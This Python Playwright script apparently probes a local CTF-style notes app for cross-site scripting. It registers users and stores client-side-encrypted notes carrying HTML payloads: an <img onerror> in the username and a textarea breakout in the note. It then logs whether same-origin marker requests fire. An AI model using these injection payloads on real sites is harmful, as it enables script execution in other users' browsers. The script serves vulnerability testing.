#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import hashlib
import json
import os
import re
from pathlib import Path
from urllib.parse import urlencode

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from playwright.sync_api import sync_playwright


NOTES_SALT_PREFIX = "varnished-notes:v1:"


def b64(raw: bytes) -> str:
    return base64.b64encode(raw).decode("ascii")


def derive_key(username: str, password: str) -> str:
    salt = (NOTES_SALT_PREFIX + username).encode()
    return hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 200000, 32).hex()


def enc_note(key_hex: str, text: str) -> str:
    key = bytes.fromhex(key_hex)
    nonce = os.urandom(12)
    ct = AESGCM(key).encrypt(nonce, text.encode(), None)
    return b64(nonce + ct)


def form_post(page, path: str, data: dict[str, str]) -> None:
    page.evaluate(
        """async ([path, body]) => {
          await fetch(path, {
            method: "POST",
            credentials: "include",
            headers: {"Content-Type": "application/x-www-form-urlencoded"},
            body
          });
        }""",
        [path, urlencode(data)],
    )


def compact_html(html: str) -> str:
    html = re.sub(r"\s+", " ", html)
    return html[:2000]


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://127.0.0.1:443")
    ap.add_argument("--out", default="/tmp/dom_capture.json")
    args = ap.parse_args()
    base = args.base.rstrip("/")

    probes = [
        {
            "name": "normal_bot_route",
            "username": "admin_domcap_normal",
            "password": "grey{LOCAL_app_xss_attempt15}",
            "note": "admin secret note domcap",
        },
        {
            "name": "username_html_payload",
            "username": "<img src=x onerror=\"fetch('/__xss_username__')\">",
            "password": "pw_username_payload",
            "note": "plain note",
        },
        {
            "name": "textarea_breakout_payload",
            "username": "textarea_domcap",
            "password": "pw_textarea_payload",
            "note": "</textarea><img src=x onerror=\"fetch('/__xss_textarea__')\">",
        },
    ]

    results: list[dict[str, object]] = []
    with sync_playwright() as p:
        browser = p.chromium.launch(executable_path=os.environ.get("CHROMIUM_PATH") or "/usr/bin/chromium", args=["--no-sandbox"])
        try:
            for probe in probes:
                context = browser.new_context(ignore_https_errors=True)
                requests: list[str] = []
                context.on("request", lambda req, requests=requests: requests.append(req.url))
                page = context.new_page()
                page.goto(base + "/register", wait_until="domcontentloaded")
                page.fill("#username", probe["username"])
                page.fill("#password", probe["password"])
                with page.expect_navigation(wait_until="domcontentloaded"):
                    page.click("button[type=submit]")
                after_register = page.content()

                key_hex = derive_key(probe["username"], probe["password"])
                form_post(page, "/note", {"enc_note": enc_note(key_hex, probe["note"])})
                page.goto(base + "/note", wait_until="domcontentloaded")
                page.wait_for_timeout(750)
                note_dom = page.content()

                results.append(
                    {
                        "name": probe["name"],
                        "url": page.url,
                        "h1_text": page.locator("h1").inner_text(),
                        "textarea_value": page.locator("#note").input_value(),
                        "note_view_html": page.locator("#note-view").inner_html(),
                        "after_register_compact": compact_html(after_register),
                        "note_dom_compact": compact_html(note_dom),
                        "xss_probe_requests": [u for u in requests if "__xss_" in u],
                    }
                )
                context.close()
        finally:
            browser.close()

    Path(args.out).write_text(json.dumps(results, indent=2))
    print(json.dumps(results, indent=2))


if __name__ == "__main__":
    main()
